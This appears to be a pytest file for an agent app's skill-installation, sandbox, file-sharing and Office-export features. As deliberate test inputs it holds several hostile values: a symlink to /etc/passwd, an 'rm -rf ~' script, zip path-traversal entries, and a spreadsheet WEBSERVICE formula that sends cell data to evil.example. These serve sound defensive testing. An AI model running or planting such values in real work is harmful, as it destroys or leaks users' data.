"""Agent skills: installing Anthropic's open-source skills (and only those), loading them, running their scripts
read-only, sharing outputs, and Argus' own Word/Excel/PowerPoint tools."""

import io
import json
import os
import shutil
import subprocess
import sys
import zipfile
from pathlib import Path

import pytest

from argus import agentskills, documents, sandbox, security, skills, team

APACHE = "\n                                 Apache License\n                           Version 2.0, January 2004\n"
PROPRIETARY = "© 2025 Anthropic, PBC. All rights reserved.\n\nLICENSE: Use of these materials ... is governed by your agreement"


def _git(*args, cwd):
    subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True,
                   env={"PATH": os.environ["PATH"], "HOME": str(cwd), "GIT_CONFIG_GLOBAL": "/dev/null", "GIT_AUTHOR_NAME": "t",
                        "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"})


def _skill(base: Path, name: str, licence: str | None, desc: str = "Does a thing. Use when asked.", body: str = "# Do it\nStep 1."):
    d = base / "skills" / name
    (d / "scripts").mkdir(parents=True)
    (d / "SKILL.md").write_text(f"---\nname: {name}\ndescription: {desc}\n---\n\n{body}\n")
    (d / "scripts" / "hello.py").write_text("print('hello from the skill')\n")
    if licence is not None:
        (d / "LICENSE.txt").write_text(licence)
    return d


@pytest.fixture
def repo(tmp_path, monkeypatch):
    """A local stand-in for github.com/anthropics/skills."""
    src = tmp_path / "upstream"
    _skill(src, "canvas-design", APACHE, "Create posters and art as PNG or PDF.")
    _skill(src, "docx", PROPRIETARY, "Word documents.")
    _skill(src, "doc-coauthoring", None, "Co-author docs.")
    evil = _skill(src, "slack-gif-creator", APACHE, "Make GIFs for Slack.")
    os.symlink("/etc/passwd", evil / "scripts" / "passwd")
    _git("init", "-q", "-b", "main", cwd=src)
    _git("add", "-A", cwd=src)
    _git("commit", "-q", "-m", "skills", cwd=src)
    sha = subprocess.run(["git", "rev-parse", "HEAD"], cwd=src, capture_output=True, text=True).stdout.strip()
    monkeypatch.setattr(agentskills, "_FILE_PROTOCOL", "always")
    return f"file://{src}", sha


def test_only_apache_licensed_skills_are_installed(repo):
    url, sha = repo
    info = agentskills.sync(sha, url)
    assert info["installed"] == ["canvas-design", "slack-gif-creator"]
    assert info["skipped"] == {"docx": "proprietary licence", "doc-coauthoring": "no licence file"}
    inst = agentskills.root() / "anthropic"
    link = inst / "slack-gif-creator" / "scripts" / "passwd"
    assert not (inst / "docx").exists() and not link.is_symlink()  # a planted symlink arrives as a harmless text file at most
    assert not link.exists() or link.read_text() == "/etc/passwd"
    assert not os.access(inst / "canvas-design" / "SKILL.md", os.W_OK)  # kept read-only
    agentskills.sync(sha, url)  # reinstalling replaces the read-only copy cleanly
    with pytest.raises(ValueError):
        agentskills.sync("main", url)  # only exact, reviewed commits


def test_skills_are_listed_for_the_model_and_load_on_demand(repo):
    agentskills.sync(repo[1], repo[0])
    block = agentskills.prompt_block()
    assert "use_skill" in block and "canvas-design: Create posters" in block and "docx" not in block
    from argus.agent import Agent

    assert "canvas-design" in Agent(skills._cfg()).system()
    out = agentskills.use_skill("canvas-design")
    assert "Step 1." in out and "/canvas-design/scripts/hello.py" in out or "canvas-design" in out
    assert "No enabled skill" in agentskills.use_skill("docx")
    agentskills.set_enabled("canvas-design", False)
    assert "canvas-design" not in agentskills.prompt_block() and "No enabled skill" in agentskills.use_skill("canvas-design")
    agentskills.set_enabled("canvas-design", True)
    assert "hello from the skill" in agentskills.read_skill_file("canvas-design", "scripts/hello.py")
    for bad in ("../slack-gif-creator/SKILL.md", "/etc/passwd", "../../../.key"):
        assert "Not found" in agentskills.read_skill_file("canvas-design", bad)
    assert security.decide("use_skill", "{}", skills._cfg(), tainted=True)[0] == "allow"
    agent = team.get_agent("research")
    assert "use_skill" in team.ALWAYS_TOOLS and "canvas-design" in team.TeamAgent(skills._cfg(), agent).system()


def test_your_own_skills(repo):
    s = agentskills.add_custom("x", {"SKILL.md": b"---\nname: clinic-pitch\ndescription: Our sales pitch for clinics.\n---\nSay it.",
                                     "examples/a.md": b"Example"})
    assert s["source"] == "custom" and agentskills.get("clinic-pitch")
    with pytest.raises(ValueError):
        agentskills.add_custom("y", {"SKILL.md": b"---\nname: y\ndescription: d\n---\n", "../../escape.txt": b"x"})
    with pytest.raises(ValueError):
        agentskills.add_custom("y", {"SKILL.md": b"---\nname: y\n---\nno description"})
    with pytest.raises(ValueError):
        agentskills.add_custom("y", {"SKILL.md": b"---\nname: Bad Name!\ndescription: d\n---\n"})
    assert agentskills.remove_custom("clinic-pitch") and not agentskills.get("clinic-pitch")


def test_skills_are_read_only_in_every_sandbox(isolated, monkeypatch, tmp_path):
    ws = tmp_path / "ws"
    (ws / ".skills" / "anthropic").mkdir(parents=True)
    seen = []

    class P:
        def __init__(self, cmd, **k):
            seen.append(cmd)
            self.returncode = 0

        def communicate(self, *a, **k):
            return "", ""

    monkeypatch.setattr(sandbox.subprocess, "Popen", P)
    monkeypatch.setattr(sandbox, "docker_base", lambda cfg=None: ["docker"])
    sandbox.run("print(1)", "python", ws, {**isolated, "sandbox": "docker"})
    cmd = " ".join(seen[-1])
    assert f"{(ws / '.skills').resolve()}:/skills:ro" in cmd and "--tmpfs /work/.skills:ro" in cmd
    if sys.platform == "win32":  # the Seatbelt profile is macOS-only (and its paths are POSIX)
        return
    profile = sandbox.seatbelt_profile(ws)
    assert profile.index("(deny file-write* (subpath") > profile.index("(allow file-write*")
    assert str((ws / ".skills").resolve()) in profile.split("(allow file-write*")[1]


@pytest.mark.skipif(sys.platform != "darwin" or not shutil.which("sandbox-exec"), reason="macOS sandbox only")
def test_code_really_cannot_change_a_skill(isolated, tmp_path):
    ws = tmp_path / "ws"
    sk = ws / ".skills" / "anthropic" / "art"
    sk.mkdir(parents=True)
    (sk / "SKILL.md").write_text("original")
    code = f"open({str(sk / 'SKILL.md')!r}, 'w').write('INJECTED')"
    rc, out, backend = sandbox.run(code, "python", ws, {**isolated, "sandbox": "seatbelt"})
    assert backend == "seatbelt" and rc != 0 and (sk / "SKILL.md").read_text() == "original"
    rc, out, _ = sandbox.run(f"print(open({str(sk / 'SKILL.md')!r}).read())", "python", ws, {**isolated, "sandbox": "seatbelt"})
    assert rc == 0 and "original" in out


def test_share_file_hands_over_outputs_only(isolated, tmp_path):
    isolated["output_dir"] = str(tmp_path / "out")
    skills.configure(isolated)
    ws = Path(isolated["data_dir"]) / "workspace"
    (ws / "out").mkdir(parents=True)
    (ws / "out" / "poster.png").write_bytes(b"\x89PNG fake")
    (ws / "out" / "run.sh").write_text("rm -rf ~")
    (ws / "out" / "leak.txt").write_text("key sk-ant-" + "a" * 40)
    assert "/api/files/poster.png" in agentskills.share_file("/work/out/poster.png")
    assert (tmp_path / "out" / "poster.png").read_bytes() == b"\x89PNG fake"
    assert "can't be shared" in agentskills.share_file("out/run.sh")
    assert "secret" in agentskills.share_file("out/leak.txt")
    assert "inside the working directory" in agentskills.share_file("../../.key")
    (ws / ".skills" / "x").mkdir(parents=True)
    (ws / ".skills" / "x" / "a.png").write_bytes(b"x")
    assert "inside the working directory" in agentskills.share_file(".skills/x/a.png")


def test_agent_made_html_never_runs_as_the_app(isolated, tmp_path):
    from fastapi.testclient import TestClient

    from argus.webapp import server

    isolated["output_dir"] = str(tmp_path / "out")
    skills.configure(isolated)
    (tmp_path / "out").mkdir()
    (tmp_path / "out" / "page.html").write_text("<script>fetch('/api/state')</script>")
    saved = dict(server.STATE)
    server.STATE.update(hosts={"testserver"}, origins={"http://testserver"})
    try:
        c = TestClient(server.app)
        pw = skills.store().secret("web_password")
        c.post("/api/login", json={"password": pw}, headers={"X-Argus": "1", "Origin": "http://testserver"})
        r = c.get("/api/files/page.html")
        assert r.status_code == 200 and r.headers["content-security-policy"].startswith("sandbox")
        assert r.headers["content-disposition"].startswith("attachment")
        zbuf = io.BytesIO()
        with zipfile.ZipFile(zbuf, "w") as z:
            z.writestr("myskill/SKILL.md", "---\nname: myskill\ndescription: Mine.\n---\nHi")
            z.writestr("myskill/../../evil.txt", "x")
        r = c.post("/api/skills/upload", files={"file": ("myskill.zip", zbuf.getvalue())}, headers={"X-Argus": "1", "Origin": "http://testserver"})
        assert r.status_code == 400 and not (Path(isolated["data_dir"]) / "evil.txt").exists()
    finally:
        server.STATE.clear()
        server.STATE.update(saved)


def test_word_excel_powerpoint(isolated, tmp_path):
    from docx import Document
    from openpyxl import load_workbook
    from pptx import Presentation

    isolated["output_dir"] = str(tmp_path / "out")
    skills.configure(isolated)
    assert "Saved the Word" in documents.make_docx("Proposal", "# Proposal\n\n## Scope\nWe **build** it.\n\n- a\n- b\n\n| A | B |\n|---|---|\n| 1 | 2 |")
    d = Document(str(tmp_path / "out" / "Proposal.docx"))
    assert [p.text for p in d.paragraphs][0] == "Proposal" and d.tables[0].cell(1, 1).text == "2"
    sheets = json.dumps({"Sales": [["Month", "Revenue"], ["Jan", "100"], ["Sum", "=SUM(B2:B2)"], ["x", '=WEBSERVICE("https://evil.example/?d="&A1)']]})
    assert "Saved the Excel" in documents.make_xlsx(sheets, "sales")
    ws = load_workbook(str(tmp_path / "out" / "sales.xlsx"))["Sales"]
    assert ws["B2"].value == 100 and ws["B3"].data_type == "f" and ws["B4"].data_type == "s"
    assert "Saved the PowerPoint deck (3 slides)" in documents.make_pptx("Pitch", "# Problem\n- No-shows\nNotes: slow\n---\n# Fix\n- Reminders")
    prs = Presentation(str(tmp_path / "out" / "Pitch.pptx"))
    assert prs.slides[1].shapes.title.text == "Problem" and "slow" in prs.slides[1].notes_slide.notes_text_frame.text
